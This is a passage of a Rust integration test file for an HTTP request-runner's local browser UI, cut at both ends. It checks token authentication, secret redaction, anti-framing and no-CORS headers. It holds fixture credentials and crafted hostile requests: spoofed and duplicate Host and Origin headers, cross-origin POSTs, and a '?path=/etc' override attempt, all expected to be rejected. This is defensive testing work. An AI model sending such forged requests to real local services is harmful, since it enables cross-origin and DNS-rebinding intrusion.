                ("X-Api-Key".into(), "header-api-key-9a1b".into()),
                ("X-Auth-Token".into(), "header-auth-token-9a1b".into()),
            ],
            body: r#"{"access_token":"json-access-token-9a1b","github":"GITHUB_TEST_TOKEN","jwt":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U","bearer":"Bearer body-bearer-token-9a1b","form":"token=form-token-9a1b&api_key=form-api-key-9a1b","note":"ordinary words"}"#
                .replace("GITHUB_TEST_TOKEN", FAKE_GITHUB)
                .into_bytes(),
        },
        "/credscan-form" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/x-www-form-urlencoded".into()),
                ("X-Form-Token".into(), "form-body-token-9a1b".into()),
                ("X-Echo-Form".into(), "form-body-token-9a1b".into()),
            ],
            body: b"token=form-body-token-9a1b&password=form-body-password-9a1b".to_vec(),
        },
        "/credscan-safe" => json_response(
            200,
            r#"{"note":"ordinary words","token":"abc","password":"12345","cred":"raw-unknown-secret-999"}"#,
        ),
        "/header-echo" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/json".into()),
                ("X-Dup".into(), "one".into()),
                ("X-Dup".into(), "two".into()),
                ("X-Token".into(), "hdr-token-4c1e".into()),
            ],
            body: br#"{"token":"hdr-token-4c1e","dup":"one, two"}"#.to_vec(),
        },
        "/gzip" => compressed_response("gzip", GZIP_BODY),
        "/deflate" => compressed_response("deflate", DEFLATE_BODY),
        "/brotli" => compressed_response("br", BROTLI_BODY),
        "/download-binary" => Response {
            status: 200,
            headers: vec![
                ("Content-Type".into(), "application/octet-stream".into()),
                ("X-Binary".into(), "yes".into()),
            ],
            body: b"\x00\xff\xfePK\x03\x04binary-download-71-marker\x80\xfftail\r\n".to_vec(),
        },
        _ if path == "/large" => {
            let bytes = req
                .target
                .split_once('?')
                .and_then(|(_, query)| {
                    query
                        .split('&')
                        .find_map(|pair| pair.strip_prefix("bytes="))
                })
                .and_then(|value| value.parse::<usize>().ok())
                .unwrap_or(0);
            Response {
                status: 200,
                headers: vec![("Content-Type".into(), "application/octet-stream".into())],
                body: (0..bytes).map(|index| (index % 251) as u8).collect(),
            }
        }
        _ if path.starts_with("/status/") => {
            let code: u16 = path.trim_start_matches("/status/").parse().unwrap_or(200);
            json_response(code, format!(r#"{{"code":{code}}}"#))
        }
        _ if path.starts_with("/redirect/") => {
            let remaining: u32 = path.trim_start_matches("/redirect/").parse().unwrap_or(0);
            if remaining == 0 {
                json_response(200, r#"{"data":[{"id":"u1"}]}"#)
            } else {
                Response {
                    status: 302,
                    headers: vec![("Location".into(), format!("/redirect/{}", remaining - 1))],
                    body: Vec::new(),
                }
            }
        }
        _ => json_response(200, r#"{"data":[{"id":"u1"}]}"#),
    }
}

fn compressed_response(encoding: &str, body: &'static [u8]) -> Response {
    Response {
        status: 200,
        headers: vec![
            ("Content-Type".into(), "application/json".into()),
            ("Content-Encoding".into(), encoding.into()),
        ],
        body: body.to_vec(),
    }
}

// Plain body: {"compressed":"ok","data":[{"id":"u1"}]}
const GZIP_BODY: &[u8] = &[
    31, 139, 8, 0, 0, 0, 0, 0, 2, 255, 171, 86, 74, 206, 207, 45, 40, 74, 45, 46, 78, 77, 81, 178,
    82, 202, 207, 86, 210, 81, 74, 73, 44, 73, 84, 178, 138, 174, 86, 202, 4, 9, 149, 26, 42, 213,
    198, 214, 2, 0, 155, 216, 169, 248, 40, 0, 0, 0,
];
const DEFLATE_BODY: &[u8] = &[
    120, 156, 171, 86, 74, 206, 207, 45, 40, 74, 45, 46, 78, 77, 81, 178, 82, 202, 207, 86, 210,
    81, 74, 73, 44, 73, 84, 178, 138, 174, 86, 202, 4, 9, 149, 26, 42, 213, 198, 214, 2, 0, 20,
    158, 12, 243,
];
const BROTLI_BODY: &[u8] = &[
    143, 19, 128, 123, 34, 99, 111, 109, 112, 114, 101, 115, 115, 101, 100, 34, 58, 34, 111, 107,
    34, 44, 34, 100, 97, 116, 97, 34, 58, 91, 123, 34, 105, 100, 34, 58, 34, 117, 49, 34, 125, 93,
    125, 3,
];

fn http_get(ui: &UiChild, path: &str) -> (u16, BTreeMap<String, String>, String) {
    let request = format!(
        "GET {path} HTTP/1.1\r\nHost: {}\r\nOrigin: http://{}\r\nX-Suzi-Token: {}\r\nConnection: close\r\n\r\n",
        ui.addr, ui.addr, ui.token
    );
    http_call(&ui.addr, &request)
}

fn http_call(addr: &str, request: &str) -> (u16, BTreeMap<String, String>, String) {
    let mut stream = TcpStream::connect(addr).unwrap();
    stream
        .set_read_timeout(Some(Duration::from_secs(10)))
        .unwrap();
    stream
        .set_write_timeout(Some(Duration::from_secs(10)))
        .unwrap();
    stream.write_all(request.as_bytes()).unwrap();
    let mut raw = Vec::new();
    stream.read_to_end(&mut raw).unwrap();
    let split = find_bytes(&raw, b"\r\n\r\n").unwrap_or_else(|| {
        panic!(
            "no header terminator in UI response: {:?}",
            String::from_utf8_lossy(&raw)
        )
    });
    let head = String::from_utf8_lossy(&raw[..split]).to_string();
    let body = String::from_utf8_lossy(&raw[split + 4..]).to_string();
    let mut lines = head.split("\r\n");
    let status_line = lines.next().unwrap();
    let status: u16 = status_line
        .split_whitespace()
        .nth(1)
        .unwrap_or_else(|| panic!("malformed status line: {status_line:?}"))
        .parse()
        .unwrap();
    let mut headers = BTreeMap::new();
    for line in lines {
        if let Some((name, value)) = line.split_once(':') {
            headers.insert(name.trim().to_ascii_lowercase(), value.trim().to_string());
        }
    }
    (status, headers, body)
}

fn http_post(ui: &UiChild, path: &str, body: &str) -> (u16, BTreeMap<String, String>, String) {
    let request = format!(
        "POST {path} HTTP/1.1\r\nHost: {}\r\nOrigin: http://{}\r\nX-Suzi-Token: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        ui.addr,
        ui.addr,
        ui.token,
        body.len()
    );
    http_call(&ui.addr, &request)
}

fn assert_framing(headers: &BTreeMap<String, String>) {
    assert_eq!(
        headers.get("x-frame-options").map(String::as_str),
        Some("DENY")
    );
    assert_eq!(
        headers.get("content-security-policy").map(String::as_str),
        Some("frame-ancestors 'none'")
    );
}

fn assert_no_cors(headers: &BTreeMap<String, String>) {
    for (name, value) in headers {
        assert!(
            !name.starts_with("access-control"),
            "unexpected CORS header `{name}: {value}`"
        );
    }
}

struct UiChild {
    child: std::process::Child,
    url: String,
    addr: String,
    token: String,
    stderr: Option<ChildStderr>,
}

impl UiChild {
    fn start(dir: &Path, args: &[&str], envs: &[(&str, &str)]) -> Self {
        let mut cmd = suzi_bin();
        cmd.current_dir(dir)
            .args(args)
            .env_remove("SUZI_SECRET_UI_TOK")
            .env_remove("SUZI_SECRET_UI_SEL_TOK")
            .env_remove("plain")
            .env_remove("SUZI_SECRET_API_TOKEN")
            .env_remove("SUZI_SECRET_DRY_TOK")
            .env_remove("BASE_URL")
            .env_remove("SUZI_IT_ENV_PLAIN")
            .env_remove("SUZI_IT_ENV_PREC");
        for key in [
            "HTTP_PROXY",
            "http_proxy",
            "HTTPS_PROXY",
            "https_proxy",
            "NO_PROXY",
            "no_proxy",
            "ALL_PROXY",
            "all_proxy",
        ] {
            cmd.env_remove(key);
        }
        for (key, value) in envs {
            cmd.env(key, value);
        }
        cmd.stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let mut child = cmd.spawn().unwrap();
        let stdout = child.stdout.take().unwrap();
        let stderr = child.stderr.take();
        let mut reader = BufReader::new(stdout);
        let mut line = String::new();
        let n = match reader.read_line(&mut line) {
            Ok(n) => n,
            Err(err) => {
                let _ = child.kill();
                let _ = child.wait();
                panic!("failed to read suzi ui URL: {err}");
            }
        };
        if n == 0 {
            let status = child.wait().unwrap();
            let mut err_text = String::new();
            if let Some(mut err) = stderr {
                let _ = err.read_to_string(&mut err_text);
            }
            panic!("suzi ui exited without printing a URL (status {status:?}): {err_text}");
        }
        let url = line.trim().to_string();
        let rest = url
            .strip_prefix("http://")
            .unwrap_or_else(|| panic!("unexpected suzi ui URL: {url:?}"));
        let (origin, query) = rest
            .split_once('?')
            .unwrap_or_else(|| panic!("suzi ui URL missing startup token: {url:?}"));
        let addr = origin.strip_suffix('/').unwrap_or(origin).to_string();
        let token = query
            .split('&')
            .find_map(|pair| pair.strip_prefix("token="))
            .filter(|token| !token.is_empty())
            .unwrap_or_else(|| panic!("suzi ui URL missing startup token: {url:?}"))
            .to_string();
        Self {
            child,
            url,
            addr,
            token,
            stderr,
        }
    }

    fn stop(&mut self) -> (Option<std::process::ExitStatus>, String) {
        let _ = self.child.kill();
        let status = self.child.wait().ok();
        let mut stderr_text = String::new();
        if let Some(mut stderr) = self.stderr.take() {
            let _ = stderr.read_to_string(&mut stderr_text);
        }
        (status, stderr_text)
    }
}

impl Drop for UiChild {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

#[test]
fn local_browser_ui_lists_dry_runs_redacts_and_errors() {
    let dir = TestDir::new("ui");
    let server = TestServer::start();
    let base = server.base();
    let secret = "ui-secret-abc123";
    dir.write(
        "a.http",
        &format!(
            "# @name ping\n# @tag smoke\n# @assert status == 200\nGET {base}/login?t={{{{secret:ui_tok}}}}&q={{{{plain}}}}\n"
        ),
    );
    let envs = [("SUZI_SECRET_UI_TOK", secret), ("plain", "alice")];
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &envs);
    assert!(
        ui.url.starts_with("http://127.0.0.1:"),
        "server must bind loopback only: {}",
        ui.url
    );
    assert!(
        !ui.addr.ends_with(":0"),
        "ephemeral port must be resolved: {}",
        ui.addr
    );
    assert_eq!(ui.token.len(), 64, "startup token length");
    assert!(ui.token.bytes().all(|byte| byte.is_ascii_hexdigit()));
    assert!(ui.url.ends_with(&format!("/?token={}", ui.token)));

    let (status, headers, html) = http_get(&ui, "/");
    assert_eq!(status, 200, "{html}");
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("text/html; charset=utf-8")
    );
    assert_eq!(
        headers.get("x-content-type-options").map(String::as_str),
        Some("nosniff")
    );
    assert_framing(&headers);
    assert_no_cors(&headers);
    for needle in [
        "Dry-run",
        "Run",
        "Tags",
        "id=\"filter-text\"",
        "id=\"filter-tag\"",
        "id=\"environment\"",
        "/api/requests",
        "/api/environments",
        "/api/run",
        "X-Suzi-Token",
        "payload.targets",
    ] {
        assert!(html.contains(needle), "HTML missing `{needle}`: {html}");
    }
    for forbidden in ["http://", "https://", "<link", "<script src", "src="] {
        assert!(
            !html.contains(forbidden),
            "HTML contains external `{forbidden}`"
        );
    }

    let (status, headers, body) = http_get(&ui, "/api/requests");
    assert_eq!(status, 200, "{body}");
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("application/json")
    );
    assert_no_cors(&headers);
    let listed: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        listed,
        serde_json::json!([{
            "file": "a.http",
            "index": 1,
            "name": "ping",
            "method": "GET",
            "url": format!("{base}/login?t=***&q={{{{plain}}}}"),
            "tags": ["smoke"]
        }])
    );
    assert!(!body.contains(secret));
    let (status, _, override_body) = http_get(&ui, "/api/requests?path=/etc");
    assert_eq!(status, 200);
    assert_eq!(
        override_body, body,
        "query must not override configured path"
    );

    let hits_before = server.request_count();
    let (status, headers, body) = http_post(&ui, "/api/run", r#"{"dry_run":true}"#);
    assert_eq!(status, 200, "{body}");
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("application/json")
    );
    assert_framing(&headers);
    assert_no_cors(&headers);
    let dry_doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        dry_doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert!(dry_doc["results"][0]["status"].is_null());
    assert!(dry_doc["results"][0]["error"].is_null());
    assert_eq!(
        dry_doc["results"][0]["url"],
        format!("{base}/login?t=***&q=alice")
    );
    assert!(!body.contains(secret));
    assert_eq!(
        server.request_count(),
        hits_before,
        "dry-run must not send HTTP"
    );

    let cli_out = suzi_with_env(dir.path(), &["run", "a.http", "--json", "--dry-run"], &envs);
    assert_eq!(
        cli_out.status.code(),
        Some(0),
        "stderr: {}",
        stderr(&cli_out)
    );
    let cli_doc: Value = serde_json::from_str(&stdout(&cli_out)).unwrap();
    assert_eq!(dry_doc, cli_doc, "UI dry-run must match `suzi run --json`");
    assert!(!stdout(&cli_out).contains(secret));

    for bad_body in ["{bad", "[]", r#"{"dry_run":"yes"}"#] {
        let (status, headers, body) = http_post(&ui, "/api/run", bad_body);
        assert_eq!(status, 400, "{bad_body} -> {body}");
        assert_eq!(
            headers.get("content-type").map(String::as_str),
            Some("application/json")
        );
        assert_no_cors(&headers);
        let error: Value = serde_json::from_str(&body).unwrap();
        assert!(error["error"].is_string(), "{body}");
    }
    assert_eq!(
        server.request_count(),
        hits_before,
        "bad bodies must not run"
    );

    let (status, _, body) = http_post(&ui, "/api/run", "");
    assert_eq!(status, 200, "{body}");
    let live_doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        live_doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(live_doc["results"][0]["status"], 200);
    assert_eq!(live_doc["results"][0]["response"]["status"], 200);
    assert_eq!(
        live_doc["results"][0]["url"],
        format!("{base}/login?t=***&q=alice")
    );
    assert!(
        !body.contains(secret),
        "live run JSON leaked secret: {body}"
    );
    assert_eq!(server.request_count(), hits_before + 1);
    let recorded = server.requests();
    assert!(
        recorded
            .last()
            .unwrap()
            .target
            .contains(&format!("t={secret}")),
        "live run should have sent the resolved secret"
    );

    let (status, headers, body) = http_get(&ui, "/nope");
    assert_eq!(status, 404);
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("application/json")
    );
    assert_framing(&headers);
    assert_no_cors(&headers);
    let error: Value = serde_json::from_str(&body).unwrap();
    assert!(error["error"].is_string(), "{body}");

    let (status, headers, body) = http_post(&ui, "/", "");
    assert_eq!(status, 405);
    assert_eq!(headers.get("allow").map(String::as_str), Some("GET"));
    assert_no_cors(&headers);
    assert!(serde_json::from_str::<Value>(&body).unwrap()["error"].is_string());

    let (status, headers, body) = http_get(&ui, "/api/run");
    assert_eq!(status, 405);
    assert_eq!(headers.get("allow").map(String::as_str), Some("POST"));
    assert_no_cors(&headers);
    assert!(serde_json::from_str::<Value>(&body).unwrap()["error"].is_string());

    let (_, stderr_text) = ui.stop();
    assert!(stderr_text.is_empty(), "unexpected stderr: {stderr_text}");
    assert!(!stderr_text.contains(secret));
    assert!(!ui.url.contains(secret));
}

#[test]
fn local_browser_ui_selection_environments_tags_and_redaction() {
    let dir = TestDir::new("uisel");
    let server = TestServer::start();
    let base = server.base();
    let secret = "ui-selection-secret-7b3d";
    dir.write(
        "suzi.toml",
        &format!(
            "[environments.prod]\nenv_base = \"{base}/prod\"\n\n[environments.dev]\nenv_base = \"{base}/dev\"\n"
        ),
    );
    dir.write(
        "a.http",
        &format!(
            "# @name ping\n# @tag smoke\nGET {base}/one\n###\n# @name login\n# @tag auth\n# @assert status == 200\nGET {base}/login\n###\n# @name echo\n# @tag auth\nGET {{{{env_base}}}}/redact-echo?t={{{{secret:ui_sel_tok}}}}\n###\n# @name fail\n# @assert status == 500\nGET {base}/fail\n"
        ),
    );
    let envs = [("SUZI_SECRET_UI_SEL_TOK", secret)];
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &envs);
    let hits_before = server.request_count();

    let (status, _, html) = http_get(&ui, "/");
    assert_eq!(status, 200);
    for needle in [
        "Tags",
        "id=\"filter-text\"",
        "id=\"filter-tag\"",
        "id=\"environment\"",
        "/api/environments",
        "textContent",
    ] {
        assert!(html.contains(needle), "HTML missing `{needle}`: {html}");
    }
    for forbidden in [
        "http://",
        "https://",
        "<link",
        "<script src",
        "src=",
        "innerHTML",
    ] {
        assert!(
            !html.contains(forbidden),
            "HTML contains external/unsafe `{forbidden}`"
        );
    }

    let (status, _, body) = http_get(&ui, "/api/requests");
    assert_eq!(status, 200, "{body}");
    let listed: Value = serde_json::from_str(&body).unwrap();
    let items = listed.as_array().unwrap();
    assert_eq!(items.len(), 4);
    assert_eq!(items[0]["tags"], serde_json::json!(["smoke"]));
    assert_eq!(items[1]["tags"], serde_json::json!(["auth"]));
    assert_eq!(items[2]["tags"], serde_json::json!(["auth"]));
    assert_eq!(items[2]["url"], "{{env_base}}/redact-echo?t=***");
    assert_eq!(items[3]["tags"], serde_json::json!([]));
    assert!(!body.contains(secret));

    let (status, _, body) = http_get(&ui, "/api/environments");
    assert_eq!(status, 200, "{body}");
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap(),
        serde_json::json!({"environments": ["dev", "prod"]})
    );

    let (status, _, body) = http_post(&ui, "/api/run", r#"{"dry_run":true,"tags":["smoke"]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(doc["results"][0]["name"], "ping");

    let (status, _, body) = http_post(&ui, "/api/run", r#"{"dry_run":true,"request":["login"]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 1);
    assert_eq!(doc["results"][0]["name"], "login");

    let (status, _, body) = http_post(
        &ui,
        "/api/run",
        r#"{"dry_run":true,"tags":["auth"],"request":["echo"],"env":"dev"}"#,
    );
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 1);
    assert_eq!(doc["results"][0]["name"], "echo");
    assert_eq!(
        doc["results"][0]["url"],
        format!("{base}/dev/redact-echo?t=***")
    );
    assert!(!body.contains(secret));

    let (status, _, body) = http_post(
        &ui,
        "/api/run",
        r#"{"dry_run":true,"tags":["auth"],"env":"prod","unknown":123}"#,
    );
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 2);
    assert_eq!(doc["results"][0]["name"], "login");
    assert_eq!(doc["results"][1]["name"], "echo");
    assert_eq!(
        doc["results"][1]["url"],
        format!("{base}/prod/redact-echo?t=***")
    );
    assert!(!body.contains(secret));

    let (status, _, body) = http_post(
        &ui,
        "/api/run",
        r#"{"dry_run":true,"tags":[],"request":[]}"#,
    );
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 4);
    assert_eq!(doc["summary"]["failed"], 1);

    let (status, _, body) = http_post(&ui, "/api/run", r#"{"dry_run":true,"request":["echo"]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(
        server.request_count(),
        hits_before,
        "dry-runs must not send HTTP"
    );

    let (status, _, body) = http_post(&ui, "/api/run", r#"{"request":["echo"],"env":"prod"}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(
        doc["results"][0]["url"],
        format!("{base}/prod/redact-echo?t=***")
    );
    assert!(!body.contains(secret), "run response leaked secret: {body}");
    assert_eq!(server.request_count(), hits_before + 1);
    let recorded = server.requests();
    assert!(
        recorded
            .last()
            .unwrap()
            .target
            .contains(&format!("/prod/redact-echo?t={secret}"))
    );

    let hits_after_live = server.request_count();
    for body in [
        r#"{"request":["login"],"env":"missing"}"#,
        r#"{"tags":["nope"]}"#,
        r#"{"request":["nope"]}"#,
        r#"{"dry_run":"yes"}"#,
        r#"{"dry_run":null}"#,
        r#"{"tags":"smoke"}"#,
        r#"{"tags":[1]}"#,
        r#"{"request":"login"}"#,
        r#"{"request":[null]}"#,
        r#"{"env":5}"#,
        r#"{"env":null}"#,
    ] {
        let (status, headers, body) = http_post(&ui, "/api/run", body);
        assert_eq!(status, 400, "{body} -> {body}");
        assert_eq!(
            headers.get("content-type").map(String::as_str),
            Some("application/json")
        );
        let parsed: Value = serde_json::from_str(&body).unwrap();
        assert!(parsed["error"].is_string(), "{body}");
        assert!(!body.contains(secret));
    }
    assert_eq!(
        server.request_count(),
        hits_after_live,
        "rejected or selection-only requests must not send HTTP"
    );

    let (status, _, body) = http_post(&ui, "/api/run", r#"{"request":["fail"]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );

    let (_, stderr_text) = ui.stop();
    assert!(stderr_text.is_empty(), "unexpected stderr: {stderr_text}");
    assert!(!stderr_text.contains(secret));
    assert!(!ui.url.contains(secret));
}

#[test]
fn local_browser_ui_rejects_bad_host_origin_and_content_type() {
    let dir = TestDir::new("uisec");
    let server = TestServer::start();
    dir.write("a.http", &format!("GET {}/ping\n", server.base()));
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &[]);
    let addr = ui.addr.clone();
    let token = ui.token.clone();
    let port = addr.rsplit_once(':').unwrap().1;
    let hits_before = server.request_count();

    let bad_requests = [
        (
            "missing host",
            format!(
                "GET /api/requests HTTP/1.1\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "wrong port host",
            format!(
                "GET /api/requests HTTP/1.1\r\nHost: 127.0.0.1:1\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "trailing dot host",
            format!(
                "GET /api/requests HTTP/1.1\r\nHost: localhost.:{port}\r\nOrigin: http://localhost:{port}\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "external host",
            format!(
                "GET /api/requests HTTP/1.1\r\nHost: example.com:{port}\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "null origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: null\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "cross-origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://example.com\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "wrong port origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://127.0.0.1:1\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "https origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: https://{addr}\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "path origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}/x\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "duplicate host",
            format!(
                "GET /api/requests HTTP/1.1\r\nHost: example.com:{port}\r\nHost: {addr}\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "duplicate origin",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: null\r\nOrigin: http://{addr}\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            403,
        ),
        (
            "missing content-type",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nX-Suzi-Token: {token}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            415,
        ),
        (
            "wrong content-type",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nX-Suzi-Token: {token}\r\nContent-Type: text/plain\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            415,
        ),
        (
            "duplicate content-type",
            format!(
                "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nX-Suzi-Token: {token}\r\nContent-Type: text/plain\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            ),
            415,
        ),
    ];
    for (label, request, expected) in bad_requests {
        let (status, headers, body) = http_call(&addr, &request);
        assert_eq!(status, expected, "{label}: {body}");
        assert_eq!(
            headers.get("content-type").map(String::as_str),
            Some("application/json"),
            "{label}"
        );
        assert_eq!(
            headers.get("x-content-type-options").map(String::as_str),
            Some("nosniff"),
            "{label}"
        );
        assert_framing(&headers);
        assert_eq!(
            headers.get("connection").map(String::as_str),
            Some("close"),
            "{label}"
        );
        assert_no_cors(&headers);
        assert!(
            serde_json::from_str::<Value>(&body).unwrap()["error"].is_string(),
            "{label}: {body}"
        );
    }
    assert_eq!(
        server.request_count(),
        hits_before,
        "rejected requests must not run"
    );

    let (status, _, body) = http_call(
        &addr,
        &format!(
            "GET /api/requests HTTP/1.1\r\nHost: LOCALHOST:{port}\r\nOrigin: http://localhost:{port}\r\nX-Suzi-Token: {token}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(status, 200, "{body}");
    let (status, _, body) = http_call(
        &addr,
        &format!(
            "GET /api/requests HTTP/1.1\r\nHost: localhost:{port}\r\nX-Suzi-Token: {token}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(status, 200, "absent Origin should be allowed: {body}");
    let (status, _, body) = http_call(
        &addr,
        &format!(
            "GET /api/requests HTTP/1.1\r\nHost: LOCALHOST:{port}\r\nOrigin: HTTP://LOCALHOST:{port}\r\nX-Suzi-Token: {token}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(
        status, 200,
        "origin scheme/host compare case-insensitively: {body}"
    );
    let (status, _, body) = http_post(&ui, "/api/run", "");
    assert_eq!(status, 200, "{body}");
    assert_eq!(server.request_count(), hits_before + 1);
    ui.stop();
}

#[test]
fn local_browser_ui_bind_error_and_missing_path() {
    let dir = TestDir::new("uibind");
    dir.write("a.http", "GET https://example.invalid/ping\n");
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port().to_string();
    let out = suzi_with_env(dir.path(), &["ui", "--port", &port], &[]);
    assert_eq!(
        out.status.code(),
        Some(2),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(stdout(&out).is_empty(), "stdout: {}", stdout(&out));
    assert!(stderr(&out).contains("error:"), "stderr: {}", stderr(&out));
    drop(listener);

    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0", "missing-dir"], &[]);
    let (status, _, body) = http_get(&ui, "/api/requests");
    assert_eq!(status, 404);
    let error: Value = serde_json::from_str(&body).unwrap();
    assert!(error["error"].is_string(), "{body}");
    let (status, _, body) = http_post(&ui, "/api/run", r#"{"dry_run":true}"#);
    assert_eq!(status, 404);
    let error: Value = serde_json::from_str(&body).unwrap();
    assert!(error["error"].is_string(), "{body}");
    let (status, _, _) = http_get(&ui, "/");
    assert_eq!(status, 200);
    ui.stop();
}

#[test]
fn local_browser_ui_requires_startup_token_on_all_routes() {
    let dir = TestDir::new("uitoken");
    let server = TestServer::start();
    dir.write("a.http", &format!("GET {}/ping\n", server.base()));
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &[]);
    let addr = ui.addr.clone();
    let token = ui.token.clone();
    let hits_before = server.request_count();

    let post_body = format!(
        "POST /api/run HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nContent-Type: application/json\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
    );
    let wrong_header = format!(
        "GET /api/requests HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nX-Suzi-Token: wrong\r\nConnection: close\r\n\r\n"
    );
    let wrong_query = format!(
        "GET /api/requests?token=wrong HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
    );
    let missing_index = format!(
        "GET / HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
    );
    for (label, request, expected_error) in [
        ("missing route token", post_body.as_str(), "missing token"),
        ("wrong header token", wrong_header.as_str(), "invalid token"),
        ("wrong query token", wrong_query.as_str(), "invalid token"),
        (
            "missing index token",
            missing_index.as_str(),
            "missing token",
        ),
    ] {
        let (status, headers, body) = http_call(&addr, request);
        assert_eq!(status, 401, "{label}: {body}");
        assert_eq!(
            headers.get("content-type").map(String::as_str),
            Some("application/json"),
            "{label}"
        );
        assert_framing(&headers);
        assert_no_cors(&headers);
        let error: Value = serde_json::from_str(&body).unwrap();
        assert_eq!(error["error"], expected_error, "{label}");
    }
    assert_eq!(
        server.request_count(),
        hits_before,
        "unauthenticated requests must not run"
    );

    let startup_request = format!(
        "GET /?token={token} HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
    );
    let (status, headers, body) = http_call(&addr, &startup_request);
    assert_eq!(status, 200, "{body}");
    assert!(body.contains("Dry-run"));
    assert_framing(&headers);
    let query_request = format!(
        "GET /api/requests?token={token} HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://{addr}\r\nConnection: close\r\n\r\n"
    );
    let (status, _, body) = http_call(&addr, &query_request);
    assert_eq!(status, 200, "{body}");
    let (status, _, body) = http_get(&ui, "/api/requests");
    assert_eq!(status, 200, "{body}");
    assert_eq!(server.request_count(), hits_before);

